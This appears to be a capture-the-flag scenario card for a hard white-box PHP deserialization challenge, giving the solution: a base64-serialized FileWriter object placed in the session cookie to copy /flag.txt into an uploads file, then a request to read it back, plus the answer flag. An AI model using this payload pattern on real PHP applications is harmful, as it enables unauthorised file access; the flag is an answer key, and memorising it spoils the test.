# Scenario 106 — PHP unserialize() POP chain

**Port:** 8106 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** DESER-PHP

Send `session` cookie = base64(serialize(new FileWriter ['path'=>'/var/www/html/uploads/out.txt','content'=>file_get_contents('/flag.txt')])). Then GET `/?dump=1` to read back.

## Flag
`FLAG{9ebe7c7fd1e3ff43234fa3d569970ce8}`
